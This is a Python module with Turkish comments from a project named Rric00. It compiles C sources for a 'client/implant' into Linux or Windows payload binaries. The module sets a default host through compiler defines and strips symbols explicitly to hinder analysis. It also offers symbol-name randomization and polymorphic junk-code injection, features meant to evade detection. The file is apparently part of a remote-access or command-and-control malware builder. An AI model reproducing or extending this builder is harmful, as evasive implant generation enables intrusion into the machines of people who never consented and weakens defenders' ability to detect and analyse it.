"""
Çapraz Platform Derleyici Modülü (Cross-Platform Compiler)
compiler.py

Bu modül, Rric00 projesinin orijinal C kaynak kodlarını (src/main_client.c, src/client/client.c, src/common/*.c)
Linux için 'gcc' veya Windows için 'x86_64-w64-mingw32-gcc' (MinGW) kullanarak derler,
sembol tablolarını 'strip' ile temizler ve 'output/' dizinine hazır payload üretir.
"""

import shutil
import subprocess
from pathlib import Path
from typing import Dict, List, Optional, Tuple


class PayloadCompiler:
    """
    Rric00 C kaynak kodlarını doğrudan tek kaynaktan (Single Source of Truth)
    hedef işletim sistemine göre derleyen ve optimize eden derleyici sınıfı.
    """

    LINUX_CC = "gcc"
    WINDOWS_CC = "x86_64-w64-mingw32-gcc"
    STRIP_TOOL = "strip"
    WINDOWS_STRIP_TOOL = "x86_64-w64-mingw32-strip"

    def __init__(self, root_dir: Optional[str] = None):
        """
        PayloadCompiler başlatıcı.

        :param root_dir: Rric00 proje kök dizini. Belirtilmezse otomatik bulunur.
        """
        self.root_dir = Path(root_dir) if root_dir else Path(__file__).resolve().parent.parent.parent
        self.include_dir = self.root_dir / "include"
        self.src_dir = self.root_dir / "src"
        self.build_tmp = self.root_dir / "generator" / ".build_tmp"

    def get_client_sources(self) -> List[Path]:
        """
        İstemci (client/implant) derlemesi için gerekli orijinal C kaynak dosyalarını listeler.
        """
        sources = [
            self.src_dir / "main_client.c",
            self.src_dir / "client" / "client.c",
            self.src_dir / "common" / "platform.c",
            self.src_dir / "common" / "network.c",
            self.src_dir / "common" / "protocol.c",
            self.src_dir / "common" / "crypto.c",
            self.src_dir / "common" / "commands.c",
            self.src_dir / "common" / "log.c",
        ]

        # Dosya varlığı kontrolü
        missing = [str(s) for s in sources if not s.exists()]
        if missing:
            raise FileNotFoundError(f"Gerekli C kaynak dosyaları eksik: {missing}")

        return sources

    def check_dependencies(self) -> Dict[str, bool]:
        """
        Sistemde derleme için gerekli araçların (gcc, mingw, strip)
        kurulu olup olmadığını kontrol eder.
        """
        return {
            "gcc": shutil.which(self.LINUX_CC) is not None,
            "mingw": shutil.which(self.WINDOWS_CC) is not None,
            "strip": shutil.which(self.STRIP_TOOL) is not None,
            "mingw_strip": shutil.which(self.WINDOWS_STRIP_TOOL) is not None,
        }

    def compile(
        self,
        target_os: str,
        output_binary: str,
        defines: Optional[List[str]] = None,
        strip: bool = True,
        randomize_vars: bool = False,
        junk_code: bool = False,
        junk_count: int = 15,
        extra_flags: Optional[List[str]] = None,
    ) -> Tuple[bool, str]:
        """
        Hedef işletim sistemine göre C kaynaklarını derler.

        :param target_os: 'linux' veya 'windows'
        :param output_binary: Üretilecek dosya yolu (örn. 'output/payload_linux')
        :param defines: -D preprocessor makro bayrakları (-DDEFAULT_HOST=... vb.)
        :param strip: Derleme sonrası binary sembollerini sıyır
        :param randomize_vars: C fonksiyon ve sembol isimlerini rastgele isimlerle değiştir (V2-2.5.2)
        :param junk_code: Polimorfik junk kod blokları enjekte et (V2-2.5.3)
        :param junk_count: Enjekte edilecek junk fonksiyon sayısı
        :param extra_flags: Ekstra gcc/mingw derleme parametreleri
        :return: (Başarılı mı?, Çıktı / Hata mesajı)
        """
        target = target_os.lower().strip()
        out_path = Path(output_binary)
        out_path.parent.mkdir(parents=True, exist_ok=True)

        try:
            sources = self.get_client_sources()
        except FileNotFoundError as e:
            return False, str(e)

        active_extra_flags = list(extra_flags) if extra_flags else []

        # V2-2.5.2: Değişken ve sembol randomizasyonu (-include renames.h)
        if randomize_vars:
            try:
                from core.obfuscator import VariableRandomizer
                randomizer = VariableRandomizer()
                header_content = randomizer.build_rename_header()
                self.build_tmp.mkdir(parents=True, exist_ok=True)
                renames_path = self.build_tmp / "renames.h"
                renames_path.write_text(header_content, encoding="utf-8")
                active_extra_flags.extend(["-include", str(renames_path)])
            except Exception as e:
                return False, f"Değişken randomizasyon başlığı oluşturulamadı: {str(e)}"

        # V2-2.5.3: Junk code ve sahte ağ dizgileri enjeksiyonu (-include junk_payload.h)
        if junk_code:
            try:
                from core.obfuscator import JunkCodeInjector
                injector = JunkCodeInjector(count=junk_count)
                junk_content = injector.generate_junk_header()
                self.build_tmp.mkdir(parents=True, exist_ok=True)
                junk_path = self.build_tmp / "junk_payload.h"
                junk_path.write_text(junk_content, encoding="utf-8")
                active_extra_flags.extend(["-include", str(junk_path)])
            except Exception as e:
                return False, f"Junk code başlığı oluşturulamadı: {str(e)}"

        if target == "linux":
            success, msg = self._compile_linux(sources, out_path, defines, strip, active_extra_flags)
        elif target == "windows":
            success, msg = self._compile_windows(sources, out_path, defines, strip, active_extra_flags)
        else:
            return False, f"Desteklenmeyen hedef işletim sistemi: {target_os}"

        if not success:
            return False, msg

        # Ekstra strip kontrolü (derleyici bayrağına ek olarak post-process strip)
        if strip:
            strip_ok, strip_msg = self.strip_binary(str(out_path), target_os=target)
            if not strip_ok:
                # Strip uyarısı ver ama derlemeyi iptal etme
                return True, f"Payload üretildi ancak strip uyarısı: {strip_msg} ({out_path.stat().st_size} bayt)"

        return True, f"Payload başarıyla üretildi: {out_path} ({out_path.stat().st_size} bayt)"

    def _compile_linux(
        self,
        sources: List[Path],
        output_path: Path,
        defines: Optional[List[str]] = None,
        strip: bool = True,
        extra_flags: Optional[List[str]] = None,
    ) -> Tuple[bool, str]:
        """Linux hedefi için gcc ile ELF derler."""
        if not shutil.which(self.LINUX_CC):
            return False, f"Linux derleyicisi ({self.LINUX_CC}) sistemde bulunamadı."

        cmd = [self.LINUX_CC, "-Wall", "-Wextra", "-I" + str(self.include_dir), "-O2"]

        if strip:
            cmd.append("-s")

        if defines:
            cmd.extend(defines)

        if extra_flags:
            cmd.extend(extra_flags)

        cmd.extend(["-o", str(output_path)])
        cmd.extend([str(s) for s in sources])
        cmd.extend(["-lz", "-lcrypto", "-lpthread"])

        try:
            res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            if res.returncode == 0:
                return True, "Linux derlemesi başarılı."
            return False, f"gcc derleme hatası:\n{res.stderr}"
        except Exception as e:
            return False, f"Derleme çalıştırılamadı: {str(e)}"

    def _compile_windows(
        self,
        sources: List[Path],
        output_path: Path,
        defines: Optional[List[str]] = None,
        strip: bool = True,
        extra_flags: Optional[List[str]] = None,
    ) -> Tuple[bool, str]:
        """Windows hedefi için MinGW ile PE/EXE derler."""
        if not shutil.which(self.WINDOWS_CC):
            return False, (
                f"MinGW cross-compiler ({self.WINDOWS_CC}) bulunamadı.\n"
                "Kurulum için: sudo apt install gcc-mingw-w64"
            )

        cmd = [self.WINDOWS_CC, "-Wall", "-Wextra", "-I" + str(self.include_dir), "-O2"]

        if strip:
            cmd.append("-s")

        if defines:
            cmd.extend(defines)

        if extra_flags:
            cmd.extend(extra_flags)

        cmd.extend(["-o", str(output_path)])
        cmd.extend([str(s) for s in sources])
        cmd.extend(["-lws2_32", "-lcrypto", "-lz", "-lpthread"])

        try:
            res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            if res.returncode == 0:
                return True, "Windows derlemesi başarılı."
            err = res.stderr
            if "-lcrypto" in err or "-lz" in err:
                err += (
                    "\n[!] Not: MinGW çapraz derleme ortamında Windows uyumlu OpenSSL (libcrypto) "
                    "veya zlib kütüphaneleri eksik olabilir."
                )
            return False, f"MinGW derleme hatası:\n{err}"
        except Exception as e:
            return False, f"MinGW derleme çalıştırılamadı: {str(e)}"

    def strip_binary(self, binary_path: str, target_os: str = "linux") -> Tuple[bool, str]:
        """Binary sembol tablosunu sıyırarak dosya boyutunu küçültür ve analizi zorlaştırır."""
        tool = self.STRIP_TOOL
        if target_os.lower() == "windows" and shutil.which(self.WINDOWS_STRIP_TOOL):
            tool = self.WINDOWS_STRIP_TOOL

        if not shutil.which(tool):
            return False, f"strip aracı ({tool}) sistemde bulunamadı."

        try:
            res = subprocess.run([tool, str(binary_path)], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            if res.returncode == 0:
                return True, "Binary başarıyla strip edildi."
            return False, f"Strip hatası:\n{res.stderr}"
        except Exception as e:
            return False, f"Strip çalıştırılamadı: {str(e)}"
